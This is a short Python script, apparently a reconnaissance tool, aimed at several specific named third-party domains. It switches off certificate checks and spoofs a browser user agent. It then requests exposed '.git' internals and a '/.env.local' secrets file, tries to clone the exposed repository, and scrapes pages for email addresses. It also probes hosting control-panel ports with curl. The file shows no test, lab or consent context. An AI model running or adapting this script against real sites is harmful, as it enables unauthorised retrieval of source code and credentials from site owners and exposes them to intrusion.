#!/usr/bin/env python3
import json, urllib.request, urllib.error, ssl, subprocess, re

UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def get(url, timeout=20, extra=None):
    h={"User-Agent":UA,"Accept":"*/*"}
    if extra: h.update(extra)
    req=urllib.request.Request(url, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            b=r.read(6000)
            return r.status, dict(r.headers), b
    except urllib.error.HTTPError as e:
        try: b=e.read(2000)
        except Exception: b=b""
        return e.code, dict(e.headers), b
    except Exception as e:
        return "ERR:"+repr(e)[:60], {}, b""

print("== RICHGUYONE .git ==")
paths=["/.git/HEAD","/.git/config","/.git/refs/heads/main","/.git/packed-refs","/.git/info/refs?service=git-upload-pack",
 "/.git/objects/info/packs","/.git/logs/HEAD","/.git/index","/.git/description","/.git/COMMIT_EDITMSG","/.git/ORIG_HEAD",
 "/.git/refs/remotes/origin/main","/.git/HEAD.lock","/.git/FETCH_HEAD","/.git/info/exclude","/.git/objects/info/alternates",
 "/.git/hooks/pre-commit","/.git/refs/tags","/.git/config.local","/.gitignore",".git/config","/.env.local"]
for p in paths:
    s,h,b=get("https://richguyone.com"+p, timeout=20)
    print(p, s, len(b), repr(b[:160]))

print("== GIT CLONE DUMB ==")
subprocess.run("D=$(mktemp -d); cd $D; timeout 60 git clone --depth 50 https://richguyone.com/.git repo 2>&1 | tail -5; ls -la $D/repo 2>/dev/null | head -20", shell=True)

print("== DOCS.MUX.LA ==")
s,h,b=get("https://docs.mux.la/", timeout=20)
print("docs", s, len(b), repr(b[:300]))
if s==200:
    t=b.decode("utf-8","replace")
    links=sorted(set(re.findall(r'href="([^"]+)"', t)))[:80]
    print("links:", links)
    for m in re.findall(r'[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+|github\.com/[A-Za-z0-9._/-]+', t)[:20]:
        print("hit:", m)

print("== G.HOTKEY.TOP ==")
s,h,b=get("https://g.hotkey.top/", timeout=20)
print("gh", s, len(b), repr(b[:400]))
if isinstance(s,int) and s<400:
    t=b.decode("utf-8","replace")
    print("srcs:", re.findall(r'src="([^"]+)"', t)[:20])
    print("links:", re.findall(r'href="([^"]+)"', t)[:20])

print("== SHAREDNY06 PORTS ==")
for u in ["http://sharedny06.loafhosts.com/","https://sharedny06.loafhosts.com/","https://sharedny06.loafhosts.com:2083/","http://sharedny06.loafhosts.com:2082/","https://sharedny06.loafhosts.com:2087/","https://sharedny06.loafhosts.com:8443/"]:
    r=subprocess.run(["curl","-sk","-m","12","-o","/tmp/x","-w","%{http_code} %{size_download}","-A",UA,u],capture_output=True,text=True)
    body=open("/tmp/x","rb").read(200) if r.returncode==0 else b""
    print(u, r.stdout, repr(body[:120]))
